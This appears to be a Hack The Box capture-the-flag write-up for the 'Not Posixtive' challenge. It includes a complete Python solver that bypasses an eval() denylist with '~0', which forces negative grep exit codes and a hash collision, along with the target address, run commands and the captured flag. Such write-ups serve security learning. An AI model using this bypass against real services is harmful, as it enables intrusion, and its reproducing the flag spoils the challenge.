# POC :  HTB "Not Posixtive"

**Challenge:** Not Posixtive  
**Target:** `154.57.164.78:33046`  
**Flag:** `HTB{ret_n3gativ3s_Ar3_b4d_P0SIX_kn3w!}`  

---

## 1. Exploit concept

`server.py` evaluates `mode` via `eval()` after a denylist that bans `-` but not `~`. `eval("~0") == -1`, so `mode` goes negative. `z = -returncode`, so ordinary exit codes `{1, 2}` produce the required win pair `{-1, -2}` :  no signals needed.

`grep` provides rc 1 (pattern not found) and rc 2 (missing file) deterministically.

Winning tuple:
- mode = `~0` (-1)
- bin = `grep`
- args = `flag.txt,y` (slot0=`flag.txt`, slot1=`y`)
- switches = `zzzz,x` (slot0=`zzzz`, slot1=`x`)

- `grep zzzz flag.txt` → rc 1 → z1 = -1
- `grep x y` → rc 2 → z2 = -2
- `hash(-1)==hash(-2)`, `-1!=-2`, same type → WIN

---

## 2. Solver script (`solve.py`)

```python
#!/usr/bin/env python3
"""
Not Posixtive :  HTB Misc / Coding (Easy)
Solver: negative mode via unary ~ bypass; grep returncodes {1,2} -> {-1,-2}.

Target: 154.57.164.78:33046
Flag:   HTB{ret_n3gativ3s_Ar3_b4d_P0SIX_kn3w!}
"""
import socket, re, sys

HOST = "154.57.164.78"
PORT = 33046

# Winning tuple
MODE  = "~0"      # eval("~0") == -1, passes check_operands (~- not banned)
BIN   = "grep"
ARG0  = "flag.txt"   # grep zzzz flag.txt -> rc 1 (pattern not found)
ARG1  = "y"          # grep x y         -> rc 2 (missing file)
SW0   = "zzzz"
SW1   = "x"


class Conn:
    def __init__(self, host, port, timeout=8):
        self.s = socket.create_connection((host, port), timeout=timeout)
        self.buf = b""
        self._read_until(b"> ")          # consume initial menu prompt

    def _read_until(self, marker, timeout=8):
        self.s.settimeout(timeout)
        while marker not in self.buf:
            try:
                ch = self.s.recv(4096)
            except socket.timeout:
                break
            if not ch:
                break
            self.buf += ch
        i = self.buf.find(marker)
        before = self.buf[:i] if i >= 0 else self.buf
        self.buf = self.buf[i + len(marker):] if i >= 0 else b""
        return before

    def send(self, text):
        self.s.sendall((text + "\n").encode())

    def cycle(self, mode, bin_, s0, a0, s1, a1, timeout=8):
        # positioned at menu prompt
        self.send("1"); self._read_until(b"(mode)> "); self.send(mode)
        self._read_until(b"> ");            self.send("2")
        self._read_until(b"(bin)> ");       self.send(bin_)
        self._read_until(b"> ");            self.send("3")
        self._read_until(b"(arg1,arg2)> "); self.send(f"{a0},{a1}")
        self._read_until(b"> ");            self.send("4")
        self._read_until(b"(switch1,switch2)> "); self.send(f"{s0},{s1}")
        self._read_until(b"> ");            self.send("5")
        return self._read_until(b"> ", timeout=timeout).decode(errors="replace")

    def close(self):
        try:
            self.s.close()
        except OSError:
            pass


def main():
    c = Conn(HOST, PORT)
    try:
        resp = c.cycle(MODE, BIN, SW0, ARG0, SW1, ARG1)
    finally:
        c.close()

    m = re.search(r"HTB\{[^}]+\}", resp)
    if m:
        print("FLAG:", m.group(0))
        return 0
    print("No flag in response:")
    print(resp[:500])
    return 1


if __name__ == "__main__":
    sys.exit(main())
```

---

## 3. Run

```bash
chmod +x solve.py
python3 solve.py
# FLAG: HTB{ret_n3gativ3s_Ar3_b4d_P0SIX_kn3w!}
```

---

## 4. Verified output

```
What an awesome player! You have beaten the competitor, you deserve this: HTB{ret_n3gativ3s_Ar3_b4d_P0SIX_kn3w!}
```

---

## 5. Why this works (one-liner)

`check_operands` denies `-` but not `~` → `mode = eval("~0") = -1` → `z = -returncode` → `grep` rc `{1,2}` yields `z = {-1,-2}` → hash collision with inequality → flag.
